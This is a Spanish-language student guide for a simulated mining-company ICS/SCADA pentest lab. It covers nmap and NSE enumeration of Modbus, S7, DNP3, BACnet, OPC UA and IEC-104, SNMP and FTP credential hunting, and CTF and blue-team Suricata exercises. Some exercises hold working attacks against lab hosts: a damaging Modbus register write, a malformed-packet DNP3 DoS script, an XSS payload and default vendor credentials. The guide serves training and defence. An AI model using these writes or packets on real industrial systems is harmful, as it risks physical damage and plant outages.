# Guía del Alumno — Laboratorio Mina El Dorado LATAM

> **Módulo 3 · Sesiones 9 a 12** — Reconocimiento y Escaneo en Entornos ICS/SCADA
> Académia de Ciberseguridad LATAM · 4 sesiones de sábado · 60% práctica / 40% teoría

---

## Antes de empezar

### Contexto del cliente (escenario)

Eres parte de un equipo de Red Team contratado por **Minera El Dorado LATAM S.A. de C.V.**, una empresa minera mexicana con operaciones de extracción aurífera en Zacatecas. Su CISO acaba de ser nombrado y descubrió que la red OT **nunca ha sido auditada**. Tu encargo: levantar un mapa completo de la infraestructura industrial, identificar protocolos, vendors, versiones de firmware y credenciales por defecto, **sin tirar la planta**.

Si causas downtime durante la auditoría, el contrato se cancela y la empresa pierde aproximadamente **USD 1,910 por minuto** en mineral no producido.

### Tu Kali

Conéctala a la red `it_network` del laboratorio:

```bash
docker network connect mina-eldorado-scada_it_network mi-kali
docker exec -it mi-kali bash
ip addr show eth1   # debe darte una IP en 172.25.20.x
```

Desde ahí ya alcanzas todo el segmento OT (172.25.10.0/24).

### Cómo se evalúa

| Criterio | Peso |
|---|---|
| Inventario completo de equipos | 20% |
| Identificación correcta de vendor/firmware | 20% |
| Hallazgo de credenciales por defecto | 15% |
| **Cero downtime durante el escaneo** | 25% |
| Reporte ejecutivo final | 20% |

> El 25% de "cero downtime" es eliminatorio si caes producción más de 2 veces. La mina lo verás en `http://localhost:8080`.

---

## MÓDULO 1 · Reconocimiento pasivo y descubrimiento de hosts

> **Diapositivas 191–196** · 1 sesión · 30% teoría / 70% práctica

### Sub-módulo 1.1 · Por qué el escaneo en OT es distinto al de IT

**Discusión teórica (15 min):**

En IT escaneas con `-T4` y nadie se inmuta. En OT, un PLC con stack TCP de 1995 puede colgar su tarea de control si recibe 200 SYN/s. Casos reales:

- 2006, planta nuclear de Browns Ferry: escaneo de un consultor congeló los PLCs de control de bombas.
- 2014, refinería en Texas: nmap con `-T4` saturó un RTU Modbus y disparó parada de emergencia.
- Estudio Digital Bond 2016: 7 de 10 modelos de PLC probados se reinician con un escaneo SYN agresivo.

**Pregunta para clase:** ¿Por qué el TCP stack de un PLC es tan frágil? (respuesta: priorizan el ciclo de scan del programa de control sobre el procesamiento de paquetes; un buffer overrun de socket = task watchdog timeout = STOP CPU).

### Sub-módulo 1.2 · Descubrimiento ARP en el segmento OT

**Práctica (45 min):**

```bash
# Lo más silencioso primero: ARP scan
sudo arp-scan --interface=eth1 172.25.10.0/24

# Equivalente con nmap
sudo nmap -sn -PR 172.25.10.0/24

# Confirmar con netdiscover en modo pasivo
sudo netdiscover -i eth1 -p
```

**Entregable de la sesión:** tabla con las 9 IPs encontradas, MAC y vendor inferido del prefijo MAC.

### Sub-módulo 1.3 · Descubrimiento ICMP y por qué no siempre funciona

```bash
# Ping sweep tradicional (muchos PLCs lo bloquean)
nmap -sn -PE 172.25.10.0/24

# Combo de probes (mejor en OT)
nmap -sn -PE -PP -PM 172.25.10.0/24

# TCP ACK ping al puerto 502 (Modbus), porque sí lo responden
nmap -sn -PA502 172.25.10.0/24
```

**Comparar resultados** y discutir: ¿por qué el ARP encontró equipos que ICMP no?

---

## MÓDULO 2 · Escaneo de puertos y huella de protocolos

> **Diapositivas 197–204** · 1 sesión · 25% teoría / 75% práctica

### Sub-módulo 2.1 · Tipos de escaneo TCP — qué dispara alarma y qué no

**Teoría rápida (20 min):** repaso de los 6 tipos de escaneo TCP:

| Tipo | Flag | Detectabilidad | OK en OT |
|---|---|---|---|
| `-sS` SYN | SYN | Media | Sí (con `--max-rate`) |
| `-sT` Connect | SYN+ACK+RST | Alta (logs completos) | Solo si lo anterior no funciona |
| `-sU` UDP | UDP | Baja pero lento | Necesario para BACnet/SNMP |
| `-sN` Null | (ninguno) | Muy alta, ilegal en algunos países | **NO** |
| `-sF` FIN | FIN | Muy alta | **NO** |
| `-sX` Xmas | FIN+PSH+URG | Muy alta | **NO** |

**Por qué NULL/FIN/Xmas son rojos en OT:** muchos stacks ICS no implementan RFC 793 correctamente y simplemente reinician.

### Sub-módulo 2.2 · El experimento controlado

**Práctica guiada (60 min):**

Vas a hacer **3 escaneos progresivos** y ver en el HMI (`http://localhost:8080`) cómo reacciona la mina.

**Escaneo 1 — Cortés (lo correcto):**
```bash
sudo nmap -sS -T2 --max-rate 50 -p 1-65535 172.25.10.21
```
Mira el HMI: el badge sigue **VERDE**, ningún PLC cae. Tarda ~10 minutos. Esto es lo profesional.

**Escaneo 2 — Agresivo:**
```bash
sudo nmap -sS -T4 -p 1-65535 172.25.10.21-26
```
Mira el HMI: el badge pasa a **AMARILLO**, aparece alerta de "tráfico elevado". Probablemente todavía no caigan PLCs, pero el SOC de un cliente real ya te bloqueó.

**Escaneo 3 — Vándalo (NO HACER EN PRODUCCIÓN REAL):**
```bash
sudo nmap -sX -T5 -p 1-65535 172.25.10.0/24
```
Mira el HMI: badge **ROJO**, banner "PRODUCCIÓN DETENIDA", contador de USD subiendo. Acabas de costarle a tu cliente miles de dólares.

**Reflexión escrita:** anota cuántos USD perdiste y cuántos minutos tardó la planta en recuperarse.

### Sub-módulo 2.3 · UDP y por qué no se puede ignorar

```bash
# BACnet vive en UDP/47808
sudo nmap -sU -p 47808 172.25.10.0/24

# SNMP vive en UDP/161
sudo nmap -sU -p 161 172.25.10.0/24

# Si haces -sU sin filtrar puertos, tarda 1 hora.
# En OT, escanea solo puertos UDP conocidos:
sudo nmap -sU -p 47808,161,1900,5683,20000 172.25.10.0/24
```

### Sub-módulo 2.4 · Detección de versión y servicios ICS

```bash
# Identificar servicio y vendor en cada puerto abierto
sudo nmap -sV --version-intensity 5 -p 502,102,44818,20000,47808,161,80,23,21,22,445 172.25.10.0/24

# Más específico para banner grabbing manual
nc -nv 172.25.10.23 80         # HTTP del PLC Siemens
telnet 172.25.10.25 23         # banner del SEL-3530
```

**Entregable de la sesión:** matriz `IP × Puerto × Servicio × Vendor × Firmware`.

---

## MÓDULO 3 · NSE para ICS y enumeración de protocolos industriales

> **Diapositiva 203 + scripts NSE de la categoría `scada`** · 1 sesión · 20% teoría / 80% práctica

### Sub-módulo 3.1 · Inventario de scripts NSE para ICS

```bash
ls /usr/share/nmap/scripts/ | grep -E "modbus|s7|enip|bacnet|dnp3|iec|fox|omron|profinet"
```

Categorías a usar: `modbus-discover`, `s7-info`, `enip-info`, `bacnet-info`.

### Sub-módulo 3.2 · Modbus TCP — Trituradora y Banda

**Teoría (10 min):** Modbus TCP funciones útiles para enumeración:
- Function 0x2B (43) sub-function 14: Read Device Identification → vendor/product/firmware
- Function 0x11: Report Slave ID
- Function 0x01/0x03: leer coils y holding registers (¡no escribas nada todavía!)

**Práctica:**
```bash
# Identificación pasiva
sudo nmap -p502 --script modbus-discover --script-args='modbus-discover.aggressive=true' 172.25.10.21

# Lectura de registros con mbtget (ya viene en Kali, si no: apt install mbtget)
mbtget -r3 -a 0 -n 10 172.25.10.21      # holding registers 0-9 de la trituradora
mbtget -r1 -a 0 -n 5  172.25.10.22      # coils 0-4 de la banda
```

**Mapa de registros que vas a descubrir:**

| Reg | Trituradora | Banda |
|---|---|---|
| HR0 | RPM consigna | Velocidad consigna |
| HR1 | RPM real | Carga (ton/h) |
| HR2 | Temp cojinete | Tensión banda |
| Coil 0 | Marcha/Paro | Marcha/Paro |

### Sub-módulo 3.3 · S7comm — Bombas Siemens

```bash
sudo nmap -p102 --script s7-info 172.25.10.23
```

Salida esperada:
```
| s7-info:
|   Module:           ES7-1214C-1 AG
|   Basic Hardware:   6ES7 214-1AG40-0XB0
|   Version:          4.5.1
|   System Name:      SIMATIC 300(1)
|   Module Type:      CPU 1214C
|_  Serial Number:    S C-K1U384562019
```

Y como la diapositiva 219 dice, **revisa siempre el web admin del PLC**:

```bash
curl http://172.25.10.23/
# Login admin/admin
```

### Sub-módulo 3.4 · EtherNet/IP — Ventilación

```bash
sudo nmap -p44818 --script enip-info 172.25.10.24
```

Te dirá: vendor 0x001D Rockwell Automation, product CompactLogix 5380, firmware 32.013, serial.

### Sub-módulo 3.5 · BACnet — Edificios

```bash
sudo nmap -sU -p47808 --script bacnet-info 172.25.10.26

# O con la herramienta dedicada
apt install -y bacnet-stack-utils
bacwi                              # Who-Is broadcast a la red
```

### Sub-módulo 3.6 · DNP3 — Cargador

```bash
sudo nmap -p20000 --script dnp3-info 172.25.10.25

# Y no olvides el telnet del SEL
telnet 172.25.10.25 23
# user: sel  pass: TAIL  (creds por defecto SEL desde 1992)
sel> show version
sel> show config
```

**Entregable:** documento de "Inventario de Activos OT" con vendor/modelo/firmware confirmados por NSE para los 6 PLCs/RTUs.

---

## MÓDULO 4 · SNMP, hosts adyacentes y credenciales por defecto

> **Diapositivas 205–222** · 1 sesión · 30% teoría / 70% práctica

### Sub-módulo 4.1 · SNMP v1/v2c en redes industriales

**Teoría (20 min):** por qué SNMP sigue siendo v1/v2c en OT en 2026:
- Switches industriales antiguos no soportan v3
- Los integradores configuran "rapidito" `public`/`private` y se olvidan
- Las MIBs propietarias (Hirschmann, Moxa, Siemens) leakean topología completa

### Sub-módulo 4.2 · Enumeración del switch Hirschmann

```bash
# Probar communities comunes
onesixtyone -c /usr/share/wordlists/communities.txt 172.25.10.30

# Walk completo con community 'public'
snmpwalk -v2c -c public 172.25.10.30 1

# Información del sistema
snmpwalk -v2c -c public 172.25.10.30 1.3.6.1.2.1.1

# Tabla de interfaces
snmpwalk -v2c -c public 172.25.10.30 1.3.6.1.2.1.2.2.1.2

# Y aquí está lo interesante — los `extend` que dejó el integrador:
snmpwalk -v2c -c public 172.25.10.30 1.3.6.1.4.1.8072.1.3.2.3.1.2
```

Vas a encontrar credenciales en plano que el integrador "se dejó". Ese es exactamente el tipo de hallazgo que va al reporte.

### Sub-módulo 4.3 · Workstation de ingeniería — vector pivote

La engineering workstation (172.25.20.40) es el **eslabón débil real** de cualquier red OT: vive en IT pero tiene credenciales y software de PLC. Se la describe en la diapositiva 215.

```bash
# FTP anónimo
ftp 172.25.20.40
ftp> user anonymous
ftp> ls
ftp> get historian.ini
ftp> get README.txt
ftp> bye

# Lee historian.ini → credenciales del historian y mapa de IPs
cat historian.ini

# SMB null session
smbclient -L //172.25.20.40 -N
enum4linux -a 172.25.20.40

# HTTP — el técnico dejó un HMI vulnerable a XSS
curl 'http://172.25.20.40/?search=<script>alert(1)</script>'
curl 'http://172.25.20.40/?debug=1'
```

### Sub-módulo 4.4 · Credenciales por defecto — la gran mina de oro

Ya tienes data del historian en el `historian.ini`. Pruébala:

```bash
# Asume que la cred es sa/Pa55w0rd2019! como dijo el .ini
mysql -h 172.25.30.50 -P 3306 -u sa -pPa55w0rd2019!

# Una vez dentro:
USE scada_historian;
SHOW TABLES;
SELECT * FROM scada_users;
SELECT * FROM plc_inventory;       # los comentarios contienen credenciales
```

### Sub-módulo 4.5 · Stuxnet didáctico

**Teoría (15 min):** la diapositiva 222 menciona Stuxnet. La esencia técnica: escribir registros fuera de rango en un PLC para destruir el equipo físico bajo control.

**Demostración (NO en clase real, solo en este lab):**
```bash
# RPM nominal de la trituradora: 700-1000
# Forzar RPM = 1500 → daño simulado al cojinete
mbtget -w6 -a 0 1500 172.25.10.21

# El HMI mostrará alerta "ESCRITURA STUXNET-LIKE DETECTADA"
# y la trituradora se irá a CRASHED
```

**Reflexión:** ¿qué controles habrían prevenido esto? (whitelist de operaciones Modbus por IP origen, validación de rangos en el PLC, firma criptográfica de comandos, segmentación de red).

---

## CAPSTONE · Pen test integrador de la mina

> **Diapositiva 238** · Sesión final · 100% práctica · 4 horas

### Escenario

Tienes 4 horas. Misión: entregar un reporte ejecutivo de auditoría de la red OT de Minera El Dorado LATAM. No puedes parar producción más de 1 vez (te lo verán en el HMI y en los logs del coordinator).

### Fases

**Fase 1 — Reconocimiento pasivo (30 min)**
- Inventario de hosts en las 3 redes
- Identificación de protocolos por puerto
- Sin escaneos agresivos

**Fase 2 — Enumeración de protocolos (60 min)**
- Vendor, modelo, firmware de cada equipo OT
- Comunidades SNMP del switch
- Mapa de registros Modbus / DBs S7 / CIP / DNP3 / BACnet

**Fase 3 — Enumeración de servicios IT (45 min)**
- Engineering workstation
- Historian
- Web del PLC Bombas

**Fase 4 — Búsqueda de credenciales (45 min)**
- Default creds en cada equipo
- Credenciales en archivos del FTP, comentarios de DB, MIBs SNMP

**Fase 5 — Demostración de impacto (30 min)** *— controlado*
- Sin tirar producción: una sola escritura demostrativa en un equipo no crítico
- Documenta el comando exacto y lo que habría pasado

**Fase 6 — Reporte ejecutivo (30 min)**
- Resumen de hallazgos
- Top 5 riesgos priorizados (CVSS-style)
- Recomendaciones de remediación
- Anexo técnico con todos los comandos usados

### Rúbrica

| Sección | Pts |
|---|---|
| Inventario completo y correcto | 20 |
| Identificación de vendor/firmware | 15 |
| Credenciales encontradas (al menos 4) | 15 |
| Cero downtime no planificado | 20 |
| Ataque controlado documentado | 10 |
| Reporte ejecutivo (lenguaje no técnico) | 10 |
| Anexo técnico reproducible | 10 |
| **Total** | **100** |

### Entregable

- PDF con el reporte ejecutivo (max 8 páginas)
- Anexo técnico con comandos (markdown o txt)
- Captura del HMI al final del ejercicio mostrando estado de la mina

---

## Anexo A · Comandos de referencia rápida

```bash
# Descubrimiento
sudo arp-scan --interface=eth1 172.25.10.0/24
sudo nmap -sn -PA502 172.25.10.0/24

# Escaneo cortés
sudo nmap -sS -T2 --max-rate 50 -p- <IP>

# NSE ICS
sudo nmap -p502   --script modbus-discover  <IP>
sudo nmap -p102   --script s7-info          <IP>
sudo nmap -p44818 --script enip-info        <IP>
sudo nmap -p20000 --script dnp3-info        <IP>
sudo nmap -sU -p47808 --script bacnet-info  <IP>

# SNMP
snmpwalk -v2c -c public  <IP>
snmpwalk -v2c -c private <IP>

# Modbus
mbtget -r3 -a <reg> -n <count> <IP>
mbtget -w6 -a <reg> <value>    <IP>

# IT pivote
ftp 172.25.20.40             # anonymous
smbclient -L //172.25.20.40 -N
enum4linux -a 172.25.20.40
mysql -h 172.25.30.50 -u sa -p
```

## Anexo B · Lectura recomendada

- NIST SP 800-82r3 — Guide to Operational Technology Security
- ISA/IEC 62443-3-3 — System Security Requirements
- Digital Bond Project Basecamp — vulnerabilidades reales en PLCs
- Langner, R. — *To Kill a Centrifuge* (análisis técnico de Stuxnet)
- DHS ICS-CERT advisories — feed de CVEs de PLCs

---

## Ejercicios v2 (extensión profesional)

### Ejercicio 6 · OPC UA — discovery y abuso de anonymous login

**Contexto:** El integrador de la planta instaló Kepware KEPServerEX V6.11
(2019) y nunca tocó la configuración de seguridad por defecto.

```bash
# Identifica el endpoint
nmap -p4840 -sV 172.25.10.27

# Discovery sin credenciales (CVE-2017-13994)
python3 << 'EOF'
from asyncua.sync import Client
c = Client('opc.tcp://172.25.10.27:4840/MinaEldorado')
endpoints = c.connect_and_get_server_endpoints()
for e in endpoints:
    print(e.EndpointUrl, e.SecurityPolicyUri)
EOF

# Anonymous browse del namespace completo (CVE-2018-8865)
python3 << 'EOF'
from asyncua.sync import Client
c = Client('opc.tcp://172.25.10.27:4840/MinaEldorado')
c.connect()
def dump(n, depth=0):
    name = n.read_browse_name().Name
    try: val = n.read_value(); print('  '*depth + f'{name} = {val}')
    except: print('  '*depth + f'{name}/')
    for ch in n.get_children(): dump(ch, depth+1)
dump(c.get_root_node())
c.disconnect()
EOF
```

**Entregable:**
- Lista de variables expuestas con datos sensibles (al menos 5)
- Captura del flag `FLAG{0pcua_4n0nym0us_l0gin_w1n}`
- Recomendación profesional con referencia a OPC UA security profiles

---

### Ejercicio 7 · IEC 60870-5-104 — comando remoto sin auth

**Contexto:** La subestación eléctrica que alimenta la mina usa un RTU ABB
560 hablando IEC-104 sin TLS ni autenticación (debilidad de diseño del
protocolo). Tu objetivo es identificar qué interruptor controla la
alimentación general de la mina y demostrar (sin ejecutarlo) que podrías
provocar un blackout.

```bash
# Identificación
nmap -p2404 --script iec-identify 172.25.10.28

# Conexión y enumeración con cliente personalizado
python3 << 'EOF'
import socket
s = socket.socket()
s.connect(('172.25.10.28', 2404))
# STARTDT activation
s.send(bytes.fromhex('680407000000'))
print('STARTDT con:', s.recv(6).hex())
# General Interrogation
s.send(bytes.fromhex('680E00000000640101000600010014'))
data = s.recv(4096)
print('GI:', data.hex())
s.close()
EOF
```

**Entregable:**
- Mapa de los 12 puntos IOA (100-105 single, 200-205 measured)
- Identificación del IOA crítico (interruptor general)
- Comando que abriría el interruptor (en formato hex, **no ejecutar**)
- Reporte ejecutivo del impacto: "blackout total mina × 8 hrs = USD X perdidos"

---

### Ejercicio 8 · DNP3 — fragmentation DoS (CVE-2013-2787)

**Contexto:** El RTU del cargador frontal SEL-3530 RTAC ejecuta firmware
R145-V1 (2013) y nunca se actualizó porque "está aislado". Demuéstrale al
cliente que un solo paquete mal formado lo derriba.

```bash
# Confirma el target
nmap -p20000 --script dnp3-info 172.25.10.25

# Disparo del CVE-2013-2787
python3 << 'EOF'
import socket
s = socket.socket()
s.connect(('172.25.10.25', 20000))
# Length declarado=200, datos reales=5 → outstation crashea
malformed = bytes.fromhex('0564C8') + b'\x00' * 5
s.send(malformed)
print('Paquete enviado. Verifica con: docker logs rtu_cargador')
s.close()
EOF

# Verifica
docker logs rtu_cargador | grep FLAG
```

**Entregable:**
- Pcap del ataque (`tcpdump -i eth0 'tcp port 20000' -w dnp3.pcap`)
- Captura del flag `FLAG{dnp3_fragm3nt4t10n_RTU_d0wn}`
- Análisis con Suricata + reglas del lab (`/captures/mina-eldorado.rules`)

---

### Ejercicio 9 · Modo CTF (capstone alternativo)

**Contexto:** Tienes 4 horas. Encuentra el máximo número de los 15 flags
escondidos sin causar más de 2 incidentes de producción (medidos por el
HMI).

**Reglas:**
- Cada flag tiene formato `FLAG{xxx}`
- Total de puntos: 100 (varían entre 5 y 10 pts cada flag)
- Penalización: -5 pts por cada minuto de producción detenida
- Bonus: +10 pts si entregas pcap de toda la sesión

**Categorías de flags:**
- Web (4 flags): HMI portal del Engineering WS
- Protocolos ICS (5 flags): Modbus, S7, DNP3, IEC-104, OPC UA
- Enumeración (3 flags): SNMP, FTP, MD5 cracking
- Post-explotación (3 flags): pivote, persistencia, exfiltración

Pista de partida: `curl -s http://172.25.20.40/ | grep -i 'cred\|flag'`

---

### Ejercicio 10 · Red Team vs Blue Team (avanzado, 6 hrs)

**Modalidad:** Equipos de 2-3. Mitad del grupo ataca, mitad defiende
desplegando Suricata con las reglas del lab.

**Equipo Rojo:**
- Ejecutar el capstone tradicional + intentar 5 flags de CTF
- Documentar técnicas usadas con MITRE ATT&CK for ICS

**Equipo Azul:**
```bash
# Desde el contenedor Kali (que también puede ser defensor)
apt install -y suricata
cp /captures/mina-eldorado.rules /etc/suricata/rules/
suricata -i eth0 -S /etc/suricata/rules/mina-eldorado.rules -l /tmp/suricata
tail -f /tmp/suricata/fast.log

# Cuenta alertas por SID
awk -F'[][]' '{print $4}' /tmp/suricata/fast.log | sort | uniq -c | sort -rn
```

- Reportar CADA alerta detectada con timestamp, IP origen, SID
- Identificar (sin saberlo de antemano) qué CVEs explotaron los rojos
- Producir mini-IR report al final

---

**Académia de Ciberseguridad LATAM** · Cohorte #22–24
